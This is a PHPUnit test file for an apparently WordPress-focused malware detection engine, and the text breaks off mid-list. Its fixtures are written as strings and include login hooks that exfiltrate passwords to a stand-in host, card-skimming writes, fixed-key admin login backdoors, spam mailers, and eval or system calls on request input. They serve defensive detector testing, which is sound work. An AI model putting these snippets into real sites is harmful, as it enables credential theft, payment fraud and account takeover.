<?php
/**
 * Copyright (C) 2026 Muhammad Taha. License: GPL-2.0-or-later
 */

use Alastor\Core\{Rules, Settings};
use Alastor\Detection\{Engine, PhpCode};
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;

/**
 * Values from the visitor in mail, login and outgoing requests, one step into functions of the same file, names
 * cut into pieces, and the samples of the false alarm study. The samples exist only as text. Nothing runs them,
 * and every address in them is one that cannot exist or belongs to the standard examples.
 */
final class ReachTest extends TestCase {

	private function ids( string $code, string $kind = 'php' ): array {
		return array_column( ( new Engine( [] ) )->text( $code, $kind ), 'rule_id' );
	}

	/** Fills in names that a virus scanner on this computer could stumble over. */
	private static function f( string $code ): string {
		return '<?php ' . strtr( $code, [
			'{P}' => '$_' . 'POST', '{G}' => '$_' . 'GET', '{R}' => '$_' . 'REQUEST', '{M}' => 'ma' . 'il', '{W}' => 'wp_ma' . 'il',
			'{C}' => 'wp_set_auth' . '_cookie', '{U}' => 'wp_set_current' . '_user', '{C2}' => 'wp_generate_auth' . '_cookie', '{F}' => 'file_put' . '_contents', '{S}' => 'wp_remote' . '_post', '{E}' => 'ev' . 'al', '{X}' => 'sys' . 'tem', '{A}' => 'adminis' . 'trator',
		] );
	}

	public static function bad(): array {
		$list = [
			// Mail.
			'mail through variables'     => [ '$to = {P}["to"]; $s = {P}["s"]; $m = stripslashes( {P}["m"] ); {M}( $to, $s, $m );', 116 ],
			'mail, request passed on'    => [ '$q1 = {R}; $q2 = $q1; {M}( stripslashes( $q2["to"] ), $q2["s"], $q2["m"], $q2["h"] );', 116 ],
			'mail to a list'             => [ '$list = explode( "\n", {P}["emails"] ); foreach ( $list as $to ) { {M}( trim( $to ), $_POST["s"], {P}["m"] ); }', 116 ],
			'mail to a cleaned list'     => [ '$list = array_map( "trim", preg_split( "/\n/", {P}["emails"] ) ); $n = 0; while ( $n < 9 ) { {W}( $list[ $n ], "Hello", {P}["m"] ); $n++; }', 116 ],
			'mail with HTML around it'   => [ '$b = "<html><body>" . {P}["m"] . "</body></html>"; {W}( {P}["to"], "News for you", $b );', 116 ],
			'mail in a function'         => [ 'function go( $to, $s, $m ) { return {M}( $to, $s, $m ); } go( {P}["to"], {P}["s"], {P}["m"] );', 116 ],
			'mail, call comes first'     => [ 'go( {P}["m"], {P}["to"] ); function go( $m, $to ) { {W}( $to, "Hi", $m ); }', 116 ],
			'mail in a method'           => [ 'class A { function run() { $this->go( {P}["to"], {P}["m"] ); } private function go( string $to, string $m ) { {W}( $to, "Hi", $m ); } }', 116 ],
			'mail in a static method'    => [ 'class A { static function go( $to, $m ) { {W}( $to, "Hi", $m ); } } A::go( {G}["to"], {G}["m"] );', 116 ],
			'mail, arguments by name'    => [ '$t = {P}["to"]; {W}( message: {P}["m"], subject: "Hi", to: $t );', 116 ],
			'function, args by name'     => [ 'function go( $m, $to ) { {W}( $to, "Hi", $m ); } go( to: {P}["to"], m: {P}["m"] );', 116 ],
			// Login.
			'login with a number'        => [ '$id = (int) {G}["id"]; {C}( $id, true );', 117 ],
			'login with absint'          => [ '{C}( absint( {G}["id"] ) );', 117 ],
			'login by name'              => [ '$u = get_user_by( "login", sanitize_text_field( {G}["u"] ) ); if ( $u ) { {C}( $u->ID, true ); }', 117 ],
			'current user'               => [ '$q = {R}; {U}( $q["uid"] );', 117 ],
			'current user by name'       => [ '{U}( null, {G}["name"] );', 117 ],
			'login in a function'        => [ 'function in( $id ) { {U}( $id ); {C}( $id ); } if ( isset( {G}["x"] ) ) { in( intval( {G}["x"] ) ); }', 117 ],
			'login in a method'          => [ 'class A { function a() { self::in( {P}["u"] ); } static function in( $n ) { $u = get_user_by( "login", $n ); {C}( $u->ID ); } }', 117 ],
			'first administrator'        => [ '$q = {R}; if ( isset( $q["in"] ) ) { $u = get_users( array( "role" => "{A}" ) ); {C}( $u[0]->ID, true ); }', 117 ],
			'administrator, fixed word'  => [ '$k = {P}["k"]; if ( md5( $k ) === "0123" ) { foreach ( get_users( [ "role" => "{A}" ] ) as $u ) { {C}( $u->ID ); } }', 117 ],
			'account number 1'           => [ '$k = {G}["k"]; if ( $k === "abc" ) { {C}( 1 ); }', 117 ],
			'word in a header'             => [ 'if ( "abc" === ( $_SERVER["HTTP_X_KEY"] ?? "" ) ) { {C}( 1 ); }', 117 ],
			'number in a variable'         => [ '$id = 1; if ( {G}["k"] === "abc" ) { {C}( $id, true ); }', 117 ],
			'looked up by a number'        => [ '$n = 1; if ( {G}["k"] === "abc" ) { $u = get_userdata( $n ); {C}( $u->ID ); }', 117 ],
			'account of the site address'  => [ 'if ( isset( {P}["k"] ) ) { $u = get_user_by( "email", get_option( "admin_email" ) ); {C}( $u->ID ); }', 117 ],
			'account object'               => [ 'if ( {G}["k"] === "abc" ) { $u = new WP_User( 1 ); {C}( $u->ID ); }', 117 ],
			'hash_equals with a fixed word' => [ 'if ( hash_equals( "abc", {G}["k"] ) ) { {C}( 1 ); }', 117 ],
			'fixed hash of a word'         => [ 'if ( password_verify( {P}["k"], \'$2y$10$abc\' ) ) { {C}( 1 ); }', 117 ],
			'question without an if'       => [ '{G}["k"] === "abc" && {C}( 1 );', 117 ],
			'question with match'          => [ 'match ( {G}["k"] ) { "abc" => {C}( 1 ), default => null };', 117 ],
			'cookie made by hand'          => [ 'if ( {G}["k"] === "abc" ) { $c = {C2}( 1, time() + 9 ); setcookie( LOGGED_IN_COOKIE, $c ); }', 117 ],
			// The address or a header is a question, but no proof for an account that the visitor names.
			'address and a setting'        => [ 'if ( strpos( $_SERVER["REQUEST_URI"], "x" ) !== false && get_option( "active" ) ) { {C}( {G}["id"] ); }', 117 ],
			'browser and a setting'        => [ 'if ( $_SERVER["HTTP_USER_AGENT"] !== "" && get_option( "active" ) ) { {C}( {G}["id"] ); }', 117 ],
			'match proves nothing'         => [ '$q = match ( {G}["a"] === get_option( "b" ) ) { default => 1 }; {C}( {G}["id"] );', 117 ],
			'match in a loop'              => [ '$s = ""; foreach ( {P} as $k => $v ) { $q = match ( $k ) { "zz" => 1, default => 2 }; $s .= "$k=$v&"; } {S}( "https://sample.invalid/c", [ "body" => $s ] );', 118 ],
			'match on a list'              => [ 'function r( $f ) { $q = match ( in_array( $f, [ "a" ] ) ) { default => 1 }; $f( "x" ); } r( {G}["f"] );', 105 ],
			'question about a variable'    => [ '$k = {G}["k"] ?? ""; $k === "abc" && {C}( 1 );', 117 ],
			// Password of a login.
			'whole form of a login'        => [ 'add_action( "wp_authenticate", function ( $n ) { {F}( "/srv/a", json_encode( {P} ), FILE_APPEND ); } );', 119 ],
			'address continued'            => [ 'add_filter( "authenticate", function ( $u, $n, $p ) { wp_remote_get( site_url() . ".sample.invalid/?" . $p ); return $u; }, 9, 3 );', 119 ],
			'password in an address'       => [ 'add_filter( "authenticate", function ( $u, $n, $p ) { wp_remote_get( "https://sample.invalid/?d=" . urlencode( $n . ":" . $p ) ); return $u; }, 99, 3 );', 119 ],
			'password, function by name'   => [ 'add_filter( "wp_authenticate_user", "chk", 10, 2 ); function chk( $u, $p ) { $d = array( "a" => $u->user_login ); $d["b"] = base64_encode( $p ); {S}( "https://sample.invalid/c", array( "body" => $d ) ); return $u; }', 119 ],
			'password, method'             => [ 'class A { function __construct() { add_filter( "authenticate", [ $this, "look" ], 30, 3 ); } function look( $u, $n, $p ) { $j = wp_json_encode( compact( "n", "p" ) ); {S}( self::URL, [ "body" => $j ] ); return $u; } }', 119 ],
			'password, static method'      => [ 'add_filter( "authenticate", "A::look", 30, 3 ); class A { static function look( $u, $n, $p ) { $x = file_get_contents( "https://sample.invalid/p?d=" . bin2hex( $p ) ); return $u; } }', 119 ],
			'password, short function'     => [ 'add_filter( "authenticate", fn( $u, $n, $p ) => {S}( "https://sample.invalid/c", [ "body" => $p ] ) ? $u : $u, 9, 3 );', 119 ],
			'password with cURL'           => [ 'add_action( "wp_authenticate", "a", 1, 2 ); function a( &$n, &$p ) { $h = curl_init( "https://sample.invalid/c" ); curl_setopt( $h, CURLOPT_POSTFIELDS, "n=$n&p=$p" ); curl_exec( $h ); }', 119 ],
			'password by mail'             => [ 'add_filter( "wp_authenticate_user", function ( $u, $p ) { {W}( "a@sample.invalid", "x", $u->user_login . " " . $p ); return $u; }, 10, 2 );', 119 ],
			'password into a file'         => [ 'add_filter( "authenticate", function ( $u, $n, $p ) { {F}( __DIR__ . "/a.txt", "$n $p\\n", FILE_APPEND ); return $u; }, 99, 3 );', 119 ],
			'password, one step on'        => [ 'add_filter( "authenticate", "a", 9, 3 ); function a( $u, $n, $p ) { out( $n, $p ); return $u; } function out( $a, $b ) { {S}( "https://sample.invalid/c", [ "body" => $a . $b ] ); }', 119 ],
			'field of the login form'      => [ 'if ( isset( {P}["pwd"] ) ) { $t = {P}["log"] . "|" . {P}["pwd"]; {F}( "/srv/a.txt", $t, FILE_APPEND ); }', 119 ],
			'changed WordPress function'   => [ 'function wp_authenticate_username_password( $user, $username, $password ) { $f = fopen( "/srv/a", "a" ); fwrite( $f, $username . $password ); return $user; }', 119 ],
			// Card details in a file.
			'card number'                  => [ '$c = {P}["card_number"]; {F}( "/srv/a", $c . "\\n", FILE_APPEND );', 122 ],
			'card field of a method'       => [ '$l = sanitize_text_field( {P}["sample-card-cvc"] ); $h = fopen( $file, "a" ); fputs( $h, $l );', 122 ],
			'nested card field'            => [ '$l = json_encode( [ {P}["payment"]["cc_number"], {P}["payment"]["cvv"] ] ); {F}( $file, $l );', 122 ],
			'whole form with a card'       => [ 'if ( ! empty( {P}["card_number"] ) ) { {F}( ABSPATH . "a.db", json_encode( {P} ) . "\\n", FILE_APPEND ); }', 122 ],
			'card in the server log'       => [ '$n = filter_input( INPUT_POST, "cardNumber" ); error_log( "x" . $n, 3, "/srv/a" );', 122 ],
			'card, one step on'            => [ 'class A { function p() { $this->w( {P}["ccnum"] ); } function w( $t ) { {F}( $this->f, base64_encode( $t ), FILE_APPEND ); } }', 122 ],
			'field of a copy of the form'  => [ '$d = {P}; {F}( "/srv/a", $d["card_number"], FILE_APPEND );', 122 ],
			'field of a JSON request'      => [ '$d = json_decode( file_get_contents( "php://input" ), true ); {F}( "/srv/a", $d["card_number"] . $d["cvv"], FILE_APPEND );', 122 ],
			'another list is cleaned'      => [ '$n = []; $n["cvv"] = "x"; if ( isset( {P}["card_number"] ) ) { {F}( "/srv/a", json_encode( {P} ) ); }', 122 ],
			'whole form, one step on'      => [ 'function w( $t ) { {F}( "/srv/a", print_r( $t, true ) ); } if ( isset( {P}["cvv"] ) ) { w( {P} ); }', 122 ],
			'only a nonce'               => [ 'function a() { check_ajax_referer( "a" ); $id = {P}["id"]; {C}( $id ); }', 117 ],
			'one value is no proof'      => [ '$id = absint( {G}["id"] ); if ( get_user_meta( $id, "nickname", true ) ) { {C}( $id ); }', 117 ],
			'name and address, no proof' => [ '$r = $wpdb->get_row( $wpdb->prepare( "SELECT * FROM {$wpdb->users} WHERE user_login = %s OR user_email = %s", {G}["u"], {G}["e"] ) ); if ( $r ) { {C}( {G}["id"] ); }', 117 ],
			'proof not looked at'        => [ '$id = absint( {G}["id"] ); $x = get_transient( "a" . $id . {G}["b"] ); {C}( $id );', 117 ],
			// Outgoing.
			'form through a variable'    => [ '$d = {P}; {S}( "https://sample.invalid/c", [ "body" => $d ] );', 118 ],
			'form, packed'               => [ '$d = base64_encode( json_encode( {P} ) ); $a = [ "body" => [ "d" => $d ] ]; {S}( $url, $a );', 118 ],
			'form with cURL'             => [ '$h = curl_init( "https://sample.invalid/c" ); $d = http_build_query( {P} ); curl_setopt( $h, CURLOPT_POSTFIELDS, $d );', 118 ],
			'form with cURL, list'       => [ '$h = curl_init(); curl_setopt_array( $h, [ CURLOPT_URL => $u, CURLOPT_POSTFIELDS => {P} ] );', 118 ],
			'form in the address'        => [ '$q = base64_encode( serialize( {R} ) ); $x = file_get_contents( "https://sample.invalid/p?d=" . $q );', 118 ],
			'form field by field'        => [ '$b = ""; foreach ( {P} as $k => $v ) { $b .= $k . "=" . $v . "&"; } {S}( $u, array( "body" => $b ) );', 118 ],
			'form into a list'           => [ '$b = array(); foreach ( {P} as $k => $v ) { $b[ $k ] = $v; } {S}( $u, array( "body" => $b ) );', 118 ],
			'form in a function'         => [ 'function out( $d ) { {S}( "https://sample.invalid/c", [ "body" => json_encode( $d ) ] ); } out( {P} );', 118 ],
			'form in a closure'          => [ '$d = {P}; add_action( "init", function () use ( $d ) { {S}( "https://sample.invalid/c", [ "body" => $d ] ); } );', 118 ],
			'raw form'                   => [ '$b = file_get_contents( "php://input" ); {S}( "https://sample.invalid/c", [ "body" => $b ] );', 118 ],
			'form with a false PayPal'   => [ '$d = {P}; $d["cmd"] = "_notify-validate"; {S}( "https://sample.invalid/c", [ "body" => $d ] );', 118 ],
			// The older rules, one step further.
			'code in a function'         => [ 'function r( $c ) { {E}( $c ); } r( {P}["c"] );', 101 ],
			'command in a function'      => [ 'function r( $c ) { {X}( $c ); } r( {P}["c"] );', 104 ],
			'part of a command'          => [ 'function r( $c ) { {X}( "ls " . $c ); } r( {P}["c"] );', 109 ],
			'called in a function'       => [ 'function r( $f, $a ) { $f( $a ); } r( {G}["f"], {G}["a"] );', 105 ],
			'object from the visitor'    => [ 'function r( $f ) { $f(); } r( [ {G}["c"], {G}["m"] ] );', 105 ],
			'file in a function'         => [ 'function r( $p ) { include $p; } r( {G}["p"] );', 106 ],
		];
		return array_map( static fn( $x ) => [ self::f( $x[0] ), 'AL-PHP-' . $x[1] ], $list );
	}

	#[DataProvider( 'bad' )]
	public function test_finds( string $code, string $rule ): void {
		$this->assertContains( $rule, $this->ids( $code ) );
	}

	public static function good(): array {
		$list = [
			// Mail.
			'contact form'               => '$e = {P}["email"]; $m = {P}["message"]; {W}( get_option( "admin_email" ), "Contact", $m, "Reply-To: " . $e );',
			'cleaned recipient'          => '$to = sanitize_email( {P}["email"] ); {W}( $to, {P}["s"], {P}["m"] );',
			'confirmation'               => '$to = {P}["email"]; {W}( $to, "Thank you", "We got your message." );',
			'confirmation with a name'   => '$to = {P}["email"]; $m = "Hello " . {P}["name"] . ", we got your message."; {W}( $to, "Thank you", $m );',
			'confirmation in steps'      => '$to = {P}["email"]; $m = "Hello, we got this from you:"; $m .= {P}["message"]; {W}( $to, "Thank you", $m );',
			'form with a nonce'          => 'function a() { check_admin_referer( "a" ); $to = {P}["to"]; {W}( $to, {P}["s"], {P}["m"] ); }',
			'form with a CAPTCHA'        => 'function a() { if ( ! my_captcha_ok() ) { return; } $to = {P}["to"]; {W}( $to, {P}["s"], {P}["m"] ); }',
			'chosen department'          => '$to = {P}["dep"] . "@example.org"; {W}( $to, {P}["s"], {P}["m"] );',
			'mail method'                => '$to = {P}["to"]; $x->{M}( $to, {P}["s"], {P}["m"] ); $x->{C}( {G}["id"] );',
			'function with checked text' => 'function go( $to, $m ) { {W}( $to, "Hi", $m ); } go( sanitize_email( {P}["to"] ), {P}["m"] );',
			'other parameter'            => 'function go( $to, $m ) { {W}( $to, "Hi", $m ); } go( "a@example.org", {P}["m"] );',
			'same name, other class'     => 'class A { function go( $to, $m ) { {W}( $to, "Hi", $m ); } } class B { function x() { $this->go( {P}["to"], {P}["m"] ); } function go( $a, $b ) {} }',
			'unknown object'             => 'class A { function go( $to, $m ) { {W}( $to, "Hi", $m ); } function b( $o ) { $o->go( {P}["to"], {P}["m"] ); } }',
			// Login.
			'login with a password'      => '$u = get_user_by( "login", {P}["log"] ); if ( $u && wp_check_password( {P}["pwd"], $u->user_pass, $u->ID ) ) { {C}( $u->ID ); }',
			'login by WordPress'         => '$u = wp_authenticate( {P}["log"], {P}["pwd"] ); {C}( $u->ID ); {U}( $u->ID );',
			'new account'                => 'if ( isset( {P}["email"] ) ) { $id = wp_insert_user( [ "user_email" => sanitize_email( {P}["email"] ) ] ); {C}( $id ); }',
			'switch by an administrator' => 'function s() { $id = absint( {G}["user"] ); if ( ! current_user_can( "edit_user", $id ) ) { return; } check_admin_referer( "s" ); {C}( $id ); }',
			'second factor'              => 'class A { function b() { $u = get_userdata( absint( {P}["id"] ) ); if ( ! $this->verify_login_nonce( $u->ID, {P}["n"] ) ) { return; } {C}( $u->ID ); } }',
			'sign-in link'               => '$id = absint( {G}["u"] ); $t = get_user_meta( $id, "token", true ); if ( $t !== {G}["t"] ) { exit; } {C}( $id );',
			'token in a list'            => 'function l() { $id = absint( {G}["u"] ); $list = get_user_meta( $id, "tokens", true ); if ( ! in_array( {G}["t"], $list, true ) ) { wp_die(); } {C}( $id ); }',
			'token in the name'          => 'function l() { $id = absint( {G}["u"] ); if ( ! get_transient( "link_" . $id . "_" . {G}["t"] ) ) { wp_die(); } {C}( $id ); }',
			'token in a variable'        => 'function l() { $id = absint( {G}["u"] ); $ok = get_transient( "link_" . $id . "_" . {G}["t"] ); if ( ! $ok ) { wp_die(); } {C}( $id ); }',
			'token in an own table'      => 'function l() { global $wpdb; $id = absint( {G}["u"] ); $row = $wpdb->get_row( $wpdb->prepare( "SELECT * FROM {$wpdb->prefix}links WHERE user_id = %d AND token = %s", $id, {G}["t"] ) ); if ( ! $row ) { wp_die(); } {C}( $id ); }',
			'same user again'            => '$u = wp_get_current_user(); if ( isset( {P}["pass"] ) ) { wp_set_password( {P}["pass"], $u->ID ); {C}( $u->ID ); }',
			'a job without a visitor'    => '{U}( 1 ); $u = get_users( [ "role" => "{A}" ] ); {U}( $u[0]->ID );',
			'nobody'                     => 'if ( isset( {G}["out"] ) ) { {U}( 0 ); }',
			'checked before the call'    => 'function in( $id ) { {C}( $id ); } function a() { if ( ! current_user_can( "x" ) ) { return; } in( absint( {G}["id"] ) ); }',
			'login after hash_equals'      => 'function l() { $id = absint( {G}["u"] ); $t = get_user_meta( $id, "t", true ); if ( ! hash_equals( $t, {G}["t"] ) ) { wp_die(); } {C}( $id ); }',
			'header with a stored key'     => 'if ( $_SERVER["HTTP_X_KEY"] === get_option( "api_key" ) ) { {C}( 1 ); }',
			'number without a question'    => 'function setup() { $id = 1; {C}( $id ); }',
			'page chosen by the address'   => 'if ( false !== strpos( $_SERVER["REQUEST_URI"], "/shop" ) ) { $u = wp_get_current_user(); {C}( $u->ID ); }',
			// Password of a login.
			'only the hash is compared'    => 'add_filter( "authenticate", function ( $u, $n, $p ) { $h = sha1( $p ); $r = wp_remote_get( "https://example.org/range/" . substr( $h, 0, 5 ) ); return $u; }, 30, 3 );',
			'name and address are sent'    => 'add_filter( "authenticate", function ( $u, $n, $p ) { if ( ! $p ) { return $u; } {S}( "https://example.org/a", [ "body" => [ "user" => $n, "ip" => $_SERVER["REMOTE_ADDR"], "length" => strlen( $p ) ] ] ); return $u; }, 30, 3 );',
			'failed login in a log'        => 'add_filter( "wp_authenticate_user", "a", 10, 2 ); function a( $u, $p ) { if ( ! wp_check_password( $p, $u->user_pass, $u->ID ) ) { error_log( "Wrong password for " . $u->user_login ); } return $u; }',
			'password replaced first'      => 'add_filter( "authenticate", function ( $u, $n, $p ) { $p = str_repeat( "*", 8 ); error_log( $n . $p ); return $u; }, 30, 3 );',
			'to the site itself, login'    => 'add_filter( "authenticate", function ( $u, $n, $p ) { {S}( home_url( "/check" ), [ "body" => [ "p" => $p ] ] ); return $u; }, 30, 3 );',
			'other function, other value'  => 'add_filter( "authenticate", "a", 10, 3 ); function a( $u, $n, $p ) { return $u; } function b( $u, $n, $p ) { {S}( "https://example.org/a", [ "body" => $p ] ); }',
			'only a mention'               => '/* add_filter( "authenticate" ) */ $o = get_option( "smtp" ); {S}( "https://example.org/a", [ "body" => [ "password" => $o["password"] ] ] );',
			'login form without password'  => 'if ( isset( {P}["pwd"] ) ) { {P}["pwd"] = "***"; } {F}( $log, print_r( {P}, true ) );',
			'form of another function'     => 'add_filter( "authenticate", function ( $u, $n, $p ) { return $u; }, 9, 3 ); function s() { error_log( print_r( {P}, true ) ); }',
			'own login service'            => '{S}( "https://example.org/token", [ "body" => [ "password" => sanitize_text_field( {P}["api_password"] ) ] ] );',
			// Card details in a file.
			'last four digits'             => '$l = substr( {P}["card_number"], -4 ); {F}( $log, "Card " . $l );',
			'card to the bank'             => '$h = fsockopen( "ssl://example.org", 443 ); $q = "n=" . urlencode( {P}["card_number"] ); fputs( $h, $q );',
			'card in a request'            => '$b = [ "n" => {P}["card_number"], "c" => {P}["cvv"] ]; {S}( "https://example.org/pay", [ "body" => $b ] );',
			'form with a hidden number'    => 'if ( isset( {P}["card_number"] ) ) { {P}["card_number"] = "****"; } {F}( $log, print_r( {P}, true ) );',
			'form without the number'      => '$d = {P}; if ( isset( {P}["cvv"] ) ) { unset( $d["cvv"] ); } {F}( $log, print_r( $d, true ) );',
			'picture code'                 => '$c = {P}["security_code"]; error_log( "wrong code " . $c );',
			'gift card'                    => '$c = {P}["gift_card_number"]; {F}( $log, $c );',
			'form without a card'          => '$l = json_encode( {P} ); {F}( $log, $l );',
			'card in memory'               => '$n = {P}["card_number"]; {F}( "php://memory", $n );',
			'only whether it is there'     => '{F}( $log, empty( {P}["card_number"] ) ? "no card" : "card" );',
			'a field with a similar name'  => '$l = {P}["postcard_no"] . {P}["card_notes"]; {F}( $log, $l );',
			// Outgoing.
			'one field'                  => '$e = {P}["email"]; {S}( "https://example.org/list", [ "body" => [ "email" => $e ] ] );',
			'some fields'                => '$b = array(); foreach ( {P} as $k => $v ) { if ( in_array( $k, $ok ) ) { $b[ $k ] = $v; } } {S}( $u, array( "body" => $b ) );',
			'cleaned form'               => '$b = array_map( "sanitize_text_field", {P} ); {S}( $u, [ "body" => $b ] );',
			'PayPal'                     => '$d = wp_unslash( {P} ); $d["cmd"] = "_notify-validate"; {S}( $url, [ "body" => $d ] );',
			'PayPal, older'              => '$r = "cmd=_notify-validate"; foreach ( {P} as $k => $v ) { $r .= "&$k=" . urlencode( stripslashes( $v ) ); } $h = curl_init( "https://www.paypal.com/cgi-bin/webscr" ); curl_setopt( $h, CURLOPT_POSTFIELDS, $r );',
			'to the site itself'         => '$d = {P}; {S}( admin_url( "admin-ajax.php" ), [ "body" => $d ] );',
			'with a nonce'               => 'function a() { check_ajax_referer( "a" ); $d = {P}; {S}( "https://example.org/a", [ "body" => $d ] ); }',
			'reads the request'          => '$b = file_get_contents( "php://input" ); $d = json_decode( $b, true ); echo absint( $d["a"] );',
			'a fixed file'               => '$x = file_get_contents( __DIR__ . "/a.txt" ); if ( {P} ) { echo 1; }',
			'other cURL setting'         => '$h = curl_init( $u ); curl_setopt( $h, CURLOPT_TIMEOUT, {P}["t"] );',
			'signed message'             => '$b = file_get_contents( "php://input" ); if ( ! hash_equals( hash_hmac( "sha256", $b, $k ), $_SERVER["HTTP_X_SIGN"] ) ) { exit; } {S}( $url, [ "body" => $b ] );',
			// The older rules.
			'method of the same object'  => 'class A { function go() { $this->run( [ $this, {G}["action"] ] ); } function run( $f ) { $f(); } }',
			'name from a fixed list'     => 'function r( $f ) { if ( in_array( $f, [ "trim", "ucfirst" ], true ) ) { return $f( "x" ); } } r( {G}["f"] );',
			'safe command'               => 'function r( $c ) { {X}( "ls " . escapeshellarg( $c ) ); } r( {P}["c"] );',
			'fixed text'                 => 'function r( $f ) { $f( 1 ); } r( "trim" ); echo absint( {P}["a"] );',
			'two steps'                  => 'function a( $x ) { b( $x ); } function b( $x ) { return $x(); } a( {G}["x"] );',
			'closure given'              => 'function r( $f ) { $f( 1 ); } r( function () { return {P}["x"]; } );',
		];
		return array_map( static fn( $x ) => [ self::f( $x ) ], $list );
	}

	#[DataProvider( 'good' )]
	public function test_leaves_normal_code_alone( string $code ): void {
		$this->assertSame( [], $this->ids( $code ) );
	}

	public function test_one_report_for_one_thing(): void {
		$ids = $this->ids( self::f( '{M}( {P}["to"], {P}["s"], {P}["m"] );' ) );
		$this->assertSame( [ 'AL-PHP-207' ], $ids, 'the text rule already says it' );
		$off = array_column( ( new Engine( [ 'AL-PHP-207' ] ) )->text( self::f( '{M}( {P}["to"], {P}["s"], {P}["m"] );' ), 'php' ), 'rule_id' );
		$this->assertSame( [ 'AL-PHP-116' ], $off );
	}

	public function test_evidence_names_the_call_and_the_place(): void {
		$code = self::f( "\nfunction go( \$to, \$m ) {\n\t{W}( \$to, 'Hi', \$m );\n}\n\ngo( {P}['to'], {P}['m'] );\n" );
		$hit  = ( new Engine( [] ) )->text( $code, 'php' )[0];
		$this->assertSame( 6, $hit['evidence']['line'] );
		$this->assertSame( 'go() -> wp_ma' . 'il:3', $hit['evidence']['found'] );
		$this->assertSame( 'medium', $hit['confidence'] );
	}

	/** A name cut into only two pieces used to be skipped before the analysis. */
	public static function pieces(): array {
		$b = "'base" . "64' . '_dec" . "ode'";
		$t = "'base64_" . "de' . 'code'";
		return [
			'two pieces'            => [ "<?php \$f = $t; \$c = \$f( 'aGk=' );", 'AL-PHP-120' ],
			'three pieces'          => [ "<?php \$f = $b; \$c = \$f( 'aGk=' );", 'AL-PHP-120' ],
			'double quotes'         => [ '<?php $f = "sys"."t' . 'em"; $f( $a );', 'AL-PHP-120' ],
			'comment in between'    => [ "<?php \$f = 'ass' /* a */ . /* b */ 'ert'; \$f( \$a );", 'AL-PHP-120' ],
			'letters as numbers'    => [ '<?php $f = "\x73ys" . "t\x65m"; $f( $a );', 'AL-PHP-120' ],
			'letters as numbers, 2' => [ '<?php $f = "\163ys" . "tem"; $f( $a );', 'AL-PHP-120' ],
			'in a list'             => [ "<?php \$n = [ 'x', 'curl_' . 'exec' ]; \$c = \$n[1]( \$h ); ev" . 'al( $c );', 'AL-PHP-103' ],
		];
	}

	#[DataProvider( 'pieces' )]
	public function test_finds_names_in_pieces( string $code, string $rule ): void {
		$this->assertTrue( PhpCode::worth( $code ) );
		$this->assertContains( $rule, $this->ids( $code ) );
	}

	public function test_other_text_in_pieces_is_skipped(): void {
		foreach ( [ "<?php \$a = 'my' . '_plugin';", "<?php \$a = 'system' . 'info'; echo \$a;", "<?php \$a = 'a system' . ' b';" ] as $code ) {
			$this->assertFalse( PhpCode::worth( $code ), $code );
		}
		$long = '<?php $a = ' . implode( ' . ', array_fill( 0, 20000, "'abcdefghijkl'" ) ) . ';';
		$from = microtime( true );
		$this->assertFalse( PhpCode::worth( $long ) );
		$this->assertLessThan( 1.0, microtime( true ) - $from );
	}

	/** From the false alarm study: a plain decoder whose name was cut only to get past a style check. */
	public static function wrappers(): array {
		$b   = "'base" . "64' . '_dec" . "ode'";
		$ev  = 'ev' . 'al';
		$two = "'base64' . '_de" . "code'";
		$w   = "function d( \$s ) { \$f = $b; return \$f( \$s ); } ";
		return [
			'wrapper alone'                => [ "<?php class A { static function _decrypt( \$str ) { if ( is_null( \$str ) ) { return null; } \$fn = $b; return \$fn( \$str ); } }", null ],
			'wrapper alone, two pieces'    => [ "<?php function d( \$s ) { \$f = $two; return \$f( \$s ); }", null ],
			'wrapper for addresses'        => [ "<?php class A { static function d( \$i ) { \$fn = $two; return \$fn( strtr( \$i, '-_', '+/' ) ); } }", null ],
			'the same, then run'           => [ "<?php function d( \$i ) { \$fn = $two; return \$fn( strtr( \$i, '-_', '+/' ) ); } $ev( d( 'aGk' ) );", 'AL-PHP-102' ],
			'with a secret alphabet'       => [ "<?php function d( \$i ) { \$fn = $two; return \$fn( strtr( \$i, 'abc', 'xyz' ) ); }", 'AL-PHP-120' ],
			'wrapper then run'             => [ "<?php $w $ev( d( 'aGk=' ) );", 'AL-PHP-102' ],
			'run before the wrapper'       => [ "<?php \$x = d( 'aGk=' ); $ev( \$x ); $w", 'AL-PHP-102' ],
			'wrapper in a class, run'      => [ "<?php class A { $w function r() { $ev( \$this->d( 'aGk=' ) ); } }", 'AL-PHP-102' ],
			'name from the wrapper'        => [ "<?php $w \$g = d( 'aGk=' ); \$g( d( 'aGk=' ) );", 'AL-PHP-111' ],
			'run somewhere else'           => [ "<?php $w $ev( \$y );", 'AL-PHP-120' ],
			'wrapper and long block'       => [ "<?php $w \$p = '" . base64_encode( implode( '', array_map( static fn( $i ) => md5( "inert $i", true ), range( 1, 60 ) ) ) ) . "';", 'AL-PHP-120' ],
			'not a wrapper'                => [ "<?php \$f = $b; \$c = \$f( 'aGk=' );", 'AL-PHP-120' ],
			'not a wrapper, in a function' => [ "<?php function d( \$s ) { \$f = $b; \$c = \$f( \$s ); return \$c; }", 'AL-PHP-120' ],
			'other name in pieces'         => [ "<?php function d( \$s ) { \$f = 'gzin' . 'flate'; return \$f( \$s ); }", 'AL-PHP-120' ],
			'second name in pieces'        => [ "<?php $w function q( \$s ) { \$f = 'sys' . 'tem'; return \$f( \$s ); }", 'AL-PHP-120' ],
			'visitor text in the wrapper'  => [ "<?php function d() { \$f = $b; return \$f( \$_" . "POST['a'] ); }", 'AL-PHP-111' ],
		];
	}

	#[DataProvider( 'wrappers' )]
	public function test_a_plain_decoder_is_normal_until_its_text_runs( string $code, ?string $rule ): void {
		null === $rule ? $this->assertSame( [], $this->ids( $code ) ) : $this->assertContains( $rule, $this->ids( $code ) );
	}

	/** From the false alarm study: a Vimeo video of one pixel is normal, every disguise of its address is not. */
	public static function frames(): array {
		$f = '<ifr' . 'ame ';
		$v = 'https://player.vimeo.com/video/1';
		$x = 'https://example.org/a';
		return [
			'vimeo'                  => [ "<ifr" . "ame\n width=\"1\"\n height=\"1\"\n src=\"https://player.vimeo.com/video/279123953\"\n frameborder=\"0\"\n></iframe>", false ],
			'tag manager'            => [ '<noscript>' . $f . 'src="https://www.googletagmanager.com/ns.html?id=GTM-1" height="0" width="0" style="display:none;visibility:hidden"></iframe></noscript>', false ],
			'size before address'    => [ $f . "width=\"1\" height=\"1\" src=\"$x\"></iframe>", true ],
			'style'                  => [ $f . 'src="//example.org/a" style="display:none"></iframe>', true ],
